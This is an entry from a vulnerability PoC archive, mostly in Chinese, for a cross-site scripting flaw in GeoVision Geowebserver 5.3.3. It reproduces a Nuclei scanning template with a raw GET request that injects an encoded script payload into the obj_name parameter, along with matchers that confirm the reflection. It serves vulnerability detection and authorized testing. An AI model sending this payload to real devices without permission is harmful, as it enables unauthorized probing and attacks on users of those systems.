---
title: 'geowebserver-xss: GeoVision Geowebserver 5.3.3 - Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: geovision
product: GeoVision Geowebserver
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/geovision-geowebserver-xss.yaml
biupoc_url: https://poc.biu.life/ti/1Lw5X8E89gl8S5HymUCI9rwZlbWvLW6f1MmiuAlF1x8Kcx4tg5GEdAe9kn6pjKc6ui6pYMgBSj4RPZJfw-qyQWHQNaBa4V6dbVEeWExHePPBzSw
references:
- https://www.exploit-db.com/exploits/50211
- https://docs.escape.tech/documentation/platform/vulnerabilities/geovision_geowebserver_lfi_xss/
- https://nvd.nist.gov/vuln/detail/CVE-2021-47795
- https://cve.imfht.com/detail/CVE-2021-47795?lang=en
- https://s4e.io/tools/geovision-geowebserver-cross-site-scripting-xss
- https://www.tenable.com/cve/CVE-2021-47795
- https://access.redhat.com/security/cve/cve-2021-47795
- https://github.com/advisories/GHSA-6m8f-gxf8-jq76
- https://app.opencve.io/cve/?vendor=geovision
- https://www.vulncheck.com/advisories/geovision-geowebserver-local-file-inclusion
---

# geowebserver-xss: GeoVision Geowebserver 5.3.3 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/1Lw5X8E89gl8S5HymUCI9rwZlbWvLW6f1MmiuAlF1x8Kcx4tg5GEdAe9kn6pjKc6ui6pYMgBSj4RPZJfw-qyQWHQNaBa4V6dbVEeWExHePPBzSw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：GeoVision Geowebserver
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

GeoVision Geowebserver 5.3.3 and prior versions are vulnerable to several cross-site scripting / HTML injection / local file inclusion / XML injection / code execution vectors because the application fails to properly sanitize user requests.

## PoC

```yaml
id: geowebserver-xss

info:
  name: GeoVision Geowebserver 5.3.3 - Cross-Site Scripting
  author: madrobot
  severity: high
  description: GeoVision Geowebserver 5.3.3 and prior versions are vulnerable to several cross-site scripting / HTML injection / local file inclusion / XML injection / code execution vectors because the application fails to properly sanitize user requests.
  reference:
    - https://packetstormsecurity.com/files/163860/geovisiongws533-lfixssxsrfexec.txt
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22
  metadata:
    max-request: 1
  tags: geowebserver,xss,packetstorm,vuln

http:
  - raw:
      - |
        GET /Visitor/bin/WebStrings.srf?file=&obj_name=%3C%2Fscript%3E%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E HTTP/1.1
        Host: {{Hostname}}
        Accept: */*

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "</script><script>alert(document.domain)</script>"
        part: body

      - type: status
        status:
          - 200

      - type: word
        part: header
        words:
          - text/html
# digest: 4a0a0047304502205b5727eda0ba3daebf759641b2e907e7e2dac8406592db98063d25906ba12824022100b0b6b74743f61927150cb2229fc821c2a35f711632f2972cbd7fbd6f2c850263:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_geowebserver-xss-geovision-geowebserver-5-3-3-cross-site-scripting.yaml`](../../pocs/2025/2025_geowebserver-xss-geovision-geowebserver-5-3-3-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/geovision-geowebserver-xss.yaml
- https://www.exploit-db.com/exploits/50211
- https://docs.escape.tech/documentation/platform/vulnerabilities/geovision_geowebserver_lfi_xss/
- https://nvd.nist.gov/vuln/detail/CVE-2021-47795
- https://cve.imfht.com/detail/CVE-2021-47795?lang=en
- https://s4e.io/tools/geovision-geowebserver-cross-site-scripting-xss
- https://www.tenable.com/cve/CVE-2021-47795
- https://access.redhat.com/security/cve/cve-2021-47795
- https://github.com/advisories/GHSA-6m8f-gxf8-jq76
- https://app.opencve.io/cve/?vendor=geovision
- https://www.vulncheck.com/advisories/geovision-geowebserver-local-file-inclusion
